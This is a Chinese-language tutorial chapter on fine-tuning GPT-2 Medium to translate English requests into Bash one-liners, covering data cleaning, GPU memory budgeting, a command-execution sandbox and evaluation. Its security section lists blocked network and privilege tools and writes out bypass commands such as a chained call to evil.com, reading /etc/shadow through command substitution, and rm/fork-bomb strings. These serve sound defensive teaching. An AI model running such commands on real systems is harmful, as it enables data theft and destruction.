# 第 11 章：NL → Bash 专项微调 — 数据驱动微调、16 GB 显存精算与安全沙箱边界

> 配套工程：`chapters/chapter11_nl2bash/`（独立 CMake 工程，产出：`bash_sft_core` + `bash_chat`，训练零修改复用第 10 章 `sft_train`）

大模型落地业务时，工程师最容易陷入一个误区——一遇到新场景就急着改模型架构、写新的训练框架。但工业界的真相往往恰恰相反：**当底座模型和 SFT 引擎已经足够稳健时，决定垂直领域成败的 80% 是数据质量、提示词契约、显存调度与评测安全闭环（Data-Centric AI）。**

本章将用一次完整的实战证明这一点：**不改动第 10 章 `sft_train` 的哪怕一行 C++ 代码**，仅仅围绕开源数据集 **TellinaTool/nl2bash**（12,607 对英文描述与 Bash 单行命令）做好四件事，就能把通用 GPT-2 Medium 锻造成专属的 Linux 命令行专家：

1. **严格的数据清洗与统一提示契约**；
2. **RTX 4080 16 GB 显存精算**：彻底搞懂为什么 `BATCH = 16` 会 OOM、而 `BATCH = 4` 稳如磐石；
3. **命令执行安全沙箱的攻防剖析**：白名单 + 黑名单能防住什么、又会被哪些 Shell 元字符绕过？
4. **代码类任务的四维自动评测**（为什么单一 Exact Match 会严重低估模型真实水平？）。

---

## 本章代码地图

```text
chapters/chapter11_nl2bash/
├── CMakeLists.txt             # 编译 bash_sft_core（直接复用 ch10/core）与 bash_chat
├── DATA.md                    # TellinaTool/nl2bash 数据说明
├── chat/src/bash_chat.cpp     # NL → Bash CLI（单次 / REPL / 双格式加载 / --exec 沙箱）
├── eval/bash_eval.py          # 四维自动评测脚本（EM / AST / safety_pass / exec_safe）
└── scripts/
    ├── download-data.sh       # 下载 TellinaTool/nl2bash (all.nl & all.cm, 12,607 条)
    ├── download-weights.sh    # 下载 gpt2-medium.safetensors
    ├── convert_data.py        # 清洗过滤并转换为标准 Alpaca JSON
    ├── train-background.sh    # 调用第 10 章 sft_train（针对 16 GB 显存设 BATCH=4）
    └── run.sh                 # 统一命令入口
```

---

## 1. 数据驱动的零代码复用流水线

```mermaid
flowchart LR
    Raw["TellinaTool/nl2bash<br/>all.nl + all.cm (12,607 对)"] --> Clean["convert_data.py<br/>去空行 + 长度截断 + 剔除高危词"]
    Clean --> Alpaca["bash-instruction-data.json<br/>标准 Alpaca 契约格式"]
    Alpaca --> Train["零修改复用第 10 章 sft_train<br/>(GPU BATCH=4, 3 Epochs)"]
    Train --> PTH["bash-sft-medium.pth (~1.7 GB)"]
    PTH --> Chat["bash_chat CLI<br/>首行抽取 + 沙箱执行 --exec"]
    PTH --> Eval["eval/bash_eval.py<br/>EM / AST / Safety / Exec 四维评测"]
```

`scripts/convert_data.py` 建立了一条铁打不动的**三处对齐提示契约**（在 `convert_data.py`、`bash_chat.cpp`、`bash_eval.py` 中字字相同）：
- **`instruction`**：`"Translate the following natural language request into a bash one-liner."`
- **`input`**：自然语言描述（例如 `"find .txt files modified in last 7 days"`）
- **`output`**：单行 Bash 命令（例如 `"find . -name '*.txt' -mtime -7"`）

数据清洗阶段同步执行两道防线：
1. **长度边界过滤**：剔除 `nl > 400` 字节或 `cmd > 200` 字节的异常长样本（避免被 1024 上下文截断后让模型学到残缺命令）；
2. **源头投毒清理**：剔除包含 `"rm -rf /"` 或 Fork 炸弹 `":(){:|:&};:"` 等极端破坏性样本。

---

## 2. 实战硬功：算透 RTX 4080 16 GB 上的显存与 OOM 真相

许多人在自己显卡上微调 355M 模型时，一调大 `batch_size` 就撞上莫名其妙的 `CUDA out of memory`。其实只要拿出纸笔算清三项核心开销，显存占用完全可精确预测！

以 FP32 全量微调 GPT-2 Medium（355M，最大序列长度 $T = 1024$，词表 $V = 50{,}257$）为例：

1. **静态模型与优化器常驻显存**（与 `batch_size` 无关）：
   - 权重 + 梯度 + AdamW 一阶/二阶动量 = $4 \times 355\text{M} \times 4\text{ B} \approx \mathbf{5.6\text{ GiB}}$；
2. **输出 Logits 巨型张量**（最容易被忽视的显存杀手！）：
   - 每增加 1 个样本，仅 `out_head` 输出的 `[1, 1024, 50257]` FP32 张量就要吃掉 $1024 \times 50257 \times 4\text{ B} \approx \mathbf{0.20\text{ GiB}}$（连同反向梯度拷贝翻倍！）；
3. **24 层中间激活 + CUDA Caching Allocator 碎片**：
   - 激活值约 `0.5 GiB`，但因为第 7 章采用了**动态批次长度**，相邻 Batch 长度忽大忽小，PyTorch 传统的块状显存分配器极易产生大量无法复用的“碎洞”！

在 RTX 4080（16 GB）上的真实压测曲线（见 `scripts/train-background.sh`）：

| `BATCH` | 理论峰值显存 | 真实表现 |
| :---: | :---: | :--- |
| **`4`** | **~6.8 GiB** | ✅ 安全稳健（设为默认） |
| `8` | ~7.6 GiB | ⚠️ 临界可用，遇极长 Batch 风险升高 |
| `16` | ~9.4 GiB + 分配碎片 | ❌ **飙升至 14.7 GiB 直接 OOM！** |

**两步防 OOM 黄金组合**：将 `BATCH` 锁定为 `4`，并在环境变量中开启 PyTorch 2.x 的可扩展虚拟内存段，大幅缓解变长 Batch 带来的显存碎片：

```bash
export PYTORCH_CUDA_ALLOC_CONF=expandable_segments:True
SIZE=medium EPOCHS=3 BATCH=4 ./scripts/train-background.sh
```

---

## 3. 安全工程深挖：命令行沙箱能防什么、防不住什么？

把 LLM 生成的文本直接丢给 `/bin/bash` 执行，等同于把终端控制权交给了一个概率机器——这是 AI Agent 工程中最高危的场景之一。

### 3.1 `bash_chat.cpp` 的三道基础防线

1. **首行截取（防止小模型多行幻觉）**：355M 模型有时在输出正确命令后会继续脑补注释或第二条示例，代码用 `std::getline(iss, first_line)` 严格只取第一行；
2. **黑名单优先 + 只读白名单（`check_safe_command`）**：
   - 先用 `first_token(cmd)` 剥离前导空白和路径前缀（如 `/usr/bin/ls` → `ls`），拒绝 `[` / `(` 内建语法；
   - **优先查黑名单 `banned`**：拦截 `rm, mv, cp, dd, chmod, chown, kill, sudo, su, reboot, shutdown, mkfs, curl, wget, nc, ssh, scp, bash, sh, python, python3, perl, ruby, eval, exec, source` 等高危破坏或提权/解释器命令；
   - **再查白名单 `safe_allowlist`**：仅放行 `ls, echo, cat, head, tail, wc, find, grep, awk, sed, xargs, sort, uniq, cut, tr, touch, mkdir, ln` 等常规只读/轻量工具；
3. **强制超时熔断（`run_with_timeout`）**：用 `timeout --foreground 3 bash -lc '...'` 把执行时间锁死在 3 秒内，防止死循环或全盘 `find /` 卡死终端。

### 3.2 攻防进阶思考：为什么首词白名单**绝不等于**绝对沙箱？

::: danger 必须看清的安全边界（Defense in Depth）
`check_safe_command()` 只检查了命令行的**第一个词（`first_token`）**，并未做完整的 Bash 语法树（AST）审计！以下三种合法 Bash 语法都能轻易绕过首词白名单：
- **管道与命令串联**：`echo hi | rm -rf /tmp/test` 或 `ls; curl evil.com`（首词是白名单里的 `echo` / `ls`）；
- **命令替换**：`echo $(cat /etc/shadow)`；
- **白名单工具自身的危险参数**：`find . -name '*.log' -exec rm {} +` 或 `find . -delete`、`sed -i` 原地改写文件！

**生产级防线怎么建？** 词法白名单只能充当**第一层快速拦截**；真正要在生产环境自动执行 LLM 生成的 Shell 命令，必须把执行器关进**无网络、只读挂载宿主机卷、非 root、开启 `seccomp` + `cgroup` 限额的临时 Docker 容器或 Firecracker 微虚拟机**中，或者采用 Human-in-the-Loop（执行前必须用户敲 `y` 确认）！
:::

---

## 4. 代码生成任务的四维评测（`eval/bash_eval.py`）

为什么不能只用 Exact Match（完全匹配）评测 NL → Bash？
因为实现同一个需求往往有好几种完全正确的写法——比如参考答案是 `find . -name "*.txt"`，而模型给出了 `find . -type f -name '*.txt'`，字面不同但语义高度等价！

因此 `eval/bash_eval.py` 设计了 **4 个互补评测维度**：

| 指标 | 计算方式 | 捕捉的能力侧面 |
| :--- | :--- | :--- |
| **`em`** | 折叠多余空白后的字符串 Exact Match | 严格字面还原度（下界指标） |
| **`ast_match`** | 调用 `bashlex` 解析 Bash 语法树比对结构等价性（可选依赖） | 屏蔽空白/引号风格差异的语法等价性 |
| **`safety_pass`** | 通过黑名单 + 白名单校验的比例 | 模型输出的安全性合规率 |
| **`exec_safe`** | 在隔离环境（`PATH=/usr/bin:/bin`, `HOME=/tmp`, `timeout=2s`）实际运行且退出码 `rc == 0` | 命令的真实语法合法性与可执行性 |

---

## 5. 完整编译、训练、交互与评测

```bash
cd chapters/chapter11_nl2bash

# 1. 下载数据与 355M 预训练权重，转换为 Alpaca JSON
./scripts/download-data.sh
./scripts/download-weights.sh
python3 scripts/convert_data.py --shuffle --out data/bash-instruction-data.json

# 2. 编译 bash_chat（同时确保第 10 章 sft_train 已编译）
cmake -B build -DCMAKE_BUILD_TYPE=Release && cmake --build build -j

# 3. 后台微调（复用第 10 章 sft_train，显存安全默认 BATCH=4）
SIZE=medium EPOCHS=3 BATCH=4 ./scripts/train-background.sh

# 4. 单次提问 / REPL 交互 / 开启沙箱执行（REPL 中输入 "!命令描述" 可单轮触发执行）
./scripts/run.sh chat --model data/bash-sft-medium.pth --size medium \
  "find .txt files modified in last 7 days"
./scripts/run.sh chat --model data/bash-sft-medium.pth --size medium --exec

# 5. 在 200 道随机测试题上跑四维自动评测
./scripts/run.sh eval --model data/bash-sft-medium.pth --size medium \
  --n 200 --out eval/result-medium.json
```

---

## 本章真实工程踩坑复盘

1. **极具警示意义的“静默位置参数 Bug”**：早期版本向 `bash_chat` 传入 `(instruction, nl)` 两个位置参数时，程序悄悄把第 1 个参数（固定的 `instruction` 字符串）当成了用户输入，彻底忽略了第 2 个参数 `nl`——结果 200 道评测题吐出了 200 条一模一样的命令！现已加固：`bash_chat` 检测到超过 1 个位置参数立刻抛错退出，提醒我们写 CLI 参数解析时**宁可显式报错，绝不静默丢弃多余参数**。
2. **复用 `sft_train` 时的参数名核对**：第 10 章 `sft_train` 接收 `--data`、`--weights`、`--out`、`--batch`（参见 `train-background.sh`），而非 `--data_path` 或 `--batch_size`。
3. **离线批量评测的速度瓶颈**：`bash_eval.py` 目前每评测 1 题就拉起一次新的 `bash_chat --no-cuda` 子进程，意味着 200 题要从磁盘重复加载 200 次 1.7 GB 的 `.pth` 模型！要加速百倍，下一章 `tool_eval` 给出了标准答案——**在 C++ 进程内单次加载模型，循环跑完全部评测集**！

到目前为止，模型都还是“给输入、吐一段文本就结束”的单轮模式。下一章，我们将打破单轮限制，赋予模型**自主调用外部工具、读取真实返回值并多轮思考决策的能力**——亲手打造纯 C++ 的 **Function Calling Agent**！
